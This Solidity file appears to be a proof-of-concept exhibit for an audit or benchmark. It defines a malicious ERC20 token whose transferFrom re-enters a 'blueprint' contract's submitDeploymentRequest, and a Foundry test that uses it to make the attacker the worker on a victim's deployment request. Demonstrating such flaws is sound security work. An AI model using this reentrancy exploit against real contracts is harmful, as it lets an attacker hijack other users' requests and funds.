// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IBlueprintSubmit_213_L07_r1 {
    function submitDeploymentRequest(bytes32 projectId, bytes32 requestID) external returns (bool);
}

contract MaliciousToken_213_L07_r1 is MockERC20 {
    address public blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    address public victim;
    address public attacker;
    bool public hookSucceeded;
    bool private triggered;

    function configure(
        address _blueprint,
        bytes32 _projectId,
        bytes32 _requestID,
        address _victim,
        address _attacker
    ) external {
        blueprint = _blueprint;
        projectId = _projectId;
        requestID = _requestID;
        victim = _victim;
        attacker = _attacker;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        if (!triggered && sender == victim) {
            triggered = true;
            try IBlueprintSubmit_213_L07_r1(blueprint).submitDeploymentRequest(projectId, requestID) {
                hookSucceeded = true;
            } catch {}
        }
        return super.transferFrom(sender, recipient, amount);
    }
}

contract Exploit_213_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "serverURL";
        bytes32 pid = keccak256("reentrancy-project");

        bytes32 reqId = keccak256(
            abi.encodePacked(block.timestamp, victim, base64Proposal, block.chainid, pid, uint256(0))
        );

        MaliciousToken_213_L07_r1 token = new MaliciousToken_213_L07_r1();
        token.configure(address(blueprint), pid, reqId, victim, attacker);

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        token.mint(victim, 100e18);
        vm.prank(victim);
        token.approve(address(blueprint), 100e18);

        vm.prank(victim);
        blueprint.createAgentWithToken(pid, base64Proposal, address(0), serverURL, address(token));

        (, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertTrue(token.hookSucceeded(), "reentrant submit did not succeed");
        assertEq(worker, attacker, "attacker is not worker");
    }
}
